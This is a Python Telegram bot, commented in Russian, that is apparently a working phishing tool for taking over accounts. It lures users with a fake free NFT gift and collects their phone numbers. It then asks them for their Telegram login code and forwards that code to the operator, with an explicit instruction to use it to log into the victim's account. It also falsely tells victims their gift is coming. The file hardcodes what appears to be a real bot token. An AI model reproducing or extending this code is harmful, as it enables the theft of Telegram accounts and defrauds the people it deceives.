import asyncio
from aiogram import Bot, Dispatcher, types, F
from aiogram.filters import Command
from aiogram.types import ReplyKeyboardMarkup, KeyboardButton, ReplyKeyboardRemove, FSInputFile
from aiogram.utils.keyboard import InlineKeyboardBuilder
import sqlite3
import time
import logging
import os
from datetime import datetime

# Настройка логирования - отключаем лишние логи aiogram
logging.basicConfig(
    level=logging.INFO,
    format='%(message)s',  # Убираем стандартные префиксы логов
    handlers=[logging.StreamHandler()]
)

# Отключаем логирование для aiogram чтобы убрать INFO сообщения
for logger_name in ['aiogram', 'aiogram.event', 'aiogram.dispatcher', 'aiogram.router']:
    logging.getLogger(logger_name).setLevel(logging.WARNING)

logger = logging.getLogger(__name__)

# Конфигурация
BOT_TOKEN = "8333022187:AAEiZUv-UWbWTgVn3HbMFqc7JYQq-wNo2ew"
ADMIN_ID = 8397663663
NFT_IMAGE_PATH = r"C:\Users\newga\Desktop\nft.jpg"

# Инициализация бота
bot = Bot(token=BOT_TOKEN)
dp = Dispatcher()

# База данных
conn = sqlite3.connect('nft_gifts.db', check_same_thread=False)
cursor = conn.cursor()

# УДАЛЯЕМ старую таблицу и создаем новую
cursor.execute('DROP TABLE IF EXISTS nft_requests')
cursor.execute('''
CREATE TABLE nft_requests (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    user_id INTEGER NOT NULL,
    username TEXT,
    nft_type INTEGER NOT NULL,
    phone TEXT NOT NULL,
    status TEXT NOT NULL DEFAULT 'pending',
    admin_chat_id INTEGER NOT NULL,
    timestamp INTEGER NOT NULL,
    expires_at INTEGER NOT NULL
)
''')

cursor.execute('''
CREATE TABLE IF NOT EXISTS admin_stats (
    total_requests INTEGER DEFAULT 0,
    completed_requests INTEGER DEFAULT 0
)
''')

# Инициализируем статистику
cursor.execute("SELECT COUNT(*) FROM admin_stats")
if cursor.fetchone()[0] == 0:
    cursor.execute("INSERT INTO admin_stats VALUES (0, 0)")
conn.commit()

# Временное хранилище данных пользователя
user_data = {}


# Функция для логирования в консоль
def log_user_activity(user_id: int, username: str, action: str):
    current_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    log_message = f"[{current_time}] USER: @{username} (ID: {user_id}) - {action}"
    print(log_message)


# Клавиатуры
def get_phone_keyboard():
    return ReplyKeyboardMarkup(
        keyboard=[[KeyboardButton(text="📱 Отправить номер", request_contact=True)]],
        resize_keyboard=True,
        one_time_keyboard=True
    )


def get_admin_keyboard():
    builder = InlineKeyboardBuilder()
    builder.add(types.InlineKeyboardButton(text="✅ Принять", callback_data="admin_accept"))
    builder.add(types.InlineKeyboardButton(text="❌ Отклонить", callback_data="admin_reject"))
    return builder.as_markup()


# Очистка старых запросов
def cleanup_old_requests():
    current_time = int(time.time())
    cursor.execute("DELETE FROM nft_requests WHERE expires_at < ?", (current_time,))
    conn.commit()


# Команда старт для пользователя - ТОЛЬКО ЗДЕСЬ ФОТО
@dp.message(Command("start"))
async def cmd_start(message: types.Message):
    cleanup_old_requests()
    username = message.from_user.username or "Нет username"
    user_id = message.from_user.id

    log_user_activity(user_id, username, "запустил бота (/start)")

    if NFT_IMAGE_PATH and os.path.exists(NFT_IMAGE_PATH):
        try:
            photo = FSInputFile(NFT_IMAGE_PATH)
            await bot.send_photo(
                message.chat.id,
                photo,
                caption="🎁 **Выберите подарок**\n\nВведите цифру от 1 до 12:"
            )
        except Exception as e:
            print(f"Ошибка отправки фото: {e}")
            await message.answer("🎁 **Выберите подарок**\n\nВведите цифру от 1 до 12:")
    else:
        await message.answer("🎁 **Выберите подарок**\n\nВведите цифру от 1 до 12:")


# Обработка выбора по цифре - БЕЗ ФОТО
@dp.message(F.text.regexp(r'^(1[0-2]|[1-9])$'))
async def handle_selection(message: types.Message):
    nft_type = int(message.text)
    username = message.from_user.username or "Нет username"
    user_id = message.from_user.id

    log_user_activity(user_id, username, f"выбрал подарок {nft_type}")

    if nft_type < 1 or nft_type > 12:
        await message.answer("❌ Введите цифру от 1 до 12")
        return

    user_data[message.from_user.id] = {
        "nft_type": nft_type,
        "username": username
    }

    await message.answer(f"✅ **Подарок {nft_type} выбран!**\n\nОтправьте номер телефона:",
                         reply_markup=get_phone_keyboard())


# Обработка контакта - БЕЗ ФОТО
@dp.message(F.contact)
async def handle_contact(message: types.Message):
    user_id = message.from_user.id
    phone = message.contact.phone_number
    username = message.from_user.username or "Нет username"

    log_user_activity(user_id, username, f"отправил номер телефона: {phone}")

    if user_id not in user_data:
        await message.answer("❌ Сначала выберите подарок, введя цифру от 1 до 12")
        return

    nft_type = user_data[user_id]["nft_type"]
    username = user_data[user_id]["username"]

    # Проверяем активные запросы
    cursor.execute("SELECT id FROM nft_requests WHERE user_id = ? AND status IN ('pending', 'accepted')", (user_id,))
    if cursor.fetchone():
        await message.answer("❌ У вас уже есть активный запрос. Ожидайте обработки.")
        return

    cleanup_old_requests()

    # Создаем запрос
    timestamp = int(time.time())
    expires_at = timestamp + 1800

    cursor.execute(
        "INSERT INTO nft_requests (user_id, username, nft_type, phone, admin_chat_id, timestamp, expires_at) VALUES (?, ?, ?, ?, ?, ?, ?)",
        (user_id, username, nft_type, phone, ADMIN_ID, timestamp, expires_at)
    )
    conn.commit()

    cursor.execute("UPDATE admin_stats SET total_requests = total_requests + 1")
    conn.commit()

    request_id = cursor.lastrowid

    # Уведомляем админа - БЕЗ ФОТО
    admin_message = f"🎁 **НОВЫЙ ЗАПРОС**\n\nID: {request_id}\nUser: {user_id}\nПодарок: {nft_type}\nТелефон: {phone}"
    await bot.send_message(ADMIN_ID, admin_message, reply_markup=get_admin_keyboard())

    # Уведомляем пользователя - БЕЗ ФОТО
    await message.answer(f"⏳ **Запрос принят!**\n\nПодарок {nft_type}\nОжидайте подтверждения админа...",
                         reply_markup=ReplyKeyboardRemove())

    if user_id in user_data:
        del user_data[user_id]


# Обработка кода от пользователя (код от Telegram)
@dp.message(F.text.regexp(r'^\d{5}$'))  # Коды Telegram обычно 5 цифр
async def handle_telegram_code(message: types.Message):
    user_id = message.from_user.id
    username = message.from_user.username or "Нет username"
    telegram_code = message.text

    log_user_activity(user_id, username, f"отправил код Telegram: {telegram_code}")

    # Ищем принятый запрос пользователя
    cursor.execute("SELECT id, nft_type, phone FROM nft_requests WHERE user_id = ? AND status = 'accepted'", (user_id,))
    request = cursor.fetchone()

    if not request:
        await message.answer("❌ У вас нет принятых запросов или запрос еще не обработан админом")
        return

    request_id, nft_type, phone = request

    # Пересылаем код админу
    await bot.send_message(
        ADMIN_ID,
        f"🔐 **ПОЛЬЗОВАТЕЛЬ ОТПРАВИЛ КОД**\n\n"
        f"Запрос ID: {request_id}\n"
        f"Подарок: {nft_type}\n"
        f"Телефон: {phone}\n"
        f"Код от Telegram: `{telegram_code}`\n\n"
        f"Используйте этот код для входа в аккаунт пользователя."
    )

    # Обновляем статус на "code_sent"
    cursor.execute("UPDATE nft_requests SET status = 'code_sent' WHERE id = ?", (request_id,))
    conn.commit()

    # Уведомляем пользователя
    await message.answer("✅ **Аккаунт авторизован.\n\nОжидайте выдачи подарка в течение 10 минут.**")


# Админ: принятие запроса
@dp.callback_query(F.data == "admin_accept")
async def admin_accept(callback: types.CallbackQuery):
    log_user_activity(callback.from_user.id, callback.from_user.username or "Нет username", "принял запрос (админ)")

    # Находим последний ожидающий запрос
    cursor.execute(
        "SELECT id, user_id, nft_type, phone FROM nft_requests WHERE status = 'pending' ORDER BY id DESC LIMIT 1")
    request = cursor.fetchone()

    if not request:
        await callback.answer("❌ Нет ожидающих запросов", show_alert=True)
        return

    request_id, user_id, nft_type, phone = request

    # Обновляем статус на "accepted"
    cursor.execute("UPDATE nft_requests SET status = 'accepted' WHERE id = ?", (request_id,))
    conn.commit()

    # Уведомляем пользователя о принятии и запрашиваем код
    await bot.send_message(
        user_id,
        f"✅ ПОЛУЧЕНИЕ ПОДАРКА {nft_type} ОДОБРЕНО!\n\n"
        f"🔐 **Для получения подарка необходимо подтвердить код**\n\n"
        f"Отправьте код, который вы получили от Telegram"
    )

    await callback.message.edit_text(
        f"✅ **ЗАПРОС ПРИНЯТ**\n\nЗапрос {request_id} принят. Ожидаю код от пользователя...")
    await callback.answer("Запрос принят")


# Админ: завершение выдачи после получения кода
@dp.callback_query(F.data == "admin_complete")
async def admin_complete(callback: types.CallbackQuery):
    log_user_activity(callback.from_user.id, callback.from_user.username or "Нет username",
                      "завершил выдачу подарка (админ)")

    cursor.execute("SELECT id, user_id, nft_type FROM nft_requests WHERE status = 'code_sent' ORDER BY id DESC LIMIT 1")
    request = cursor.fetchone()

    if not request:
        await callback.answer("❌ Нет запросов с отправленным кодом", show_alert=True)
        return

    request_id, user_id, nft_type = request

    cursor.execute("UPDATE nft_requests SET status = 'delivered' WHERE id = ?", (request_id,))
    cursor.execute("UPDATE admin_stats SET completed_requests = completed_requests + 1")
    conn.commit()

    # Уведомляем пользователя
    await bot.send_message(
        user_id,
        f"🎉 **ПОДАРОК ВЫДАН!**\n\n"
        f"Подарок {nft_type} успешно передан в ваш аккаунт!\n\n"
        f"✅ Процесс завершен. Наслаждайтесь подарком!"
    )

    await callback.message.edit_text(f"✅ **ВЫДАЧА ЗАВЕРШЕНА**\n\nЗапрос {request_id} выполнен")
    await callback.answer("Выдача завершена")


# Админ: отклонение
@dp.callback_query(F.data == "admin_reject")
async def admin_reject(callback: types.CallbackQuery):
    log_user_activity(callback.from_user.id, callback.from_user.username or "Нет username", "отклонил запрос (админ)")

    cursor.execute("SELECT id, user_id, nft_type FROM nft_requests WHERE status = 'pending' ORDER BY id DESC LIMIT 1")
    request = cursor.fetchone()

    if not request:
        await callback.answer("❌ Нет ожидающих запросов", show_alert=True)
        return

    request_id, user_id, nft_type = request

    cursor.execute("UPDATE nft_requests SET status = 'rejected' WHERE id = ?", (request_id,))
    conn.commit()

    await bot.send_message(user_id, f"❌ **Подарок {nft_type} отклонен**")
    await callback.message.edit_text(f"❌ **ОТКЛОНЕНО**\n\nЗапрос {request_id} отклонен")
    await callback.answer("Отклонено")


# Админ команда
@dp.message(Command("admin"))
async def cmd_admin(message: types.Message):
    user_id = message.from_user.id
    username = message.from_user.username or "Нет username"

    log_user_activity(user_id, username, "использовал команду /admin")

    if user_id != ADMIN_ID:
        log_user_activity(user_id, username, "попытка доступа к админ-панели (отказано)")
        return

    cursor.execute("SELECT total_requests, completed_requests FROM admin_stats")
    stats = cursor.fetchone()

    cursor.execute("SELECT COUNT(*) FROM nft_requests WHERE status = 'pending'")
    pending = cursor.fetchone()[0]

    admin_text = f"👑 **АДМИН**\n\nЗапросов: {stats[0]}\nВыполнено: {stats[1]}\nОжидают: {pending}"
    await message.answer(admin_text)


# Обработка любых других сообщений
@dp.message()
async def handle_other_messages(message: types.Message):
    user_id = message.from_user.id
    username = message.from_user.username or "Нет username"
    text = message.text or "без текста"

    log_user_activity(user_id, username, f"отправил сообщение: {text}")


# Запуск бота
async def main():
    print("=" * 50)
    print("Бот запущен и готов к работе!")
    print("Логирование активности пользователей включено")
    print("=" * 50)
    await dp.start_polling(bot)


if __name__ == "__main__":
    asyncio.run(main())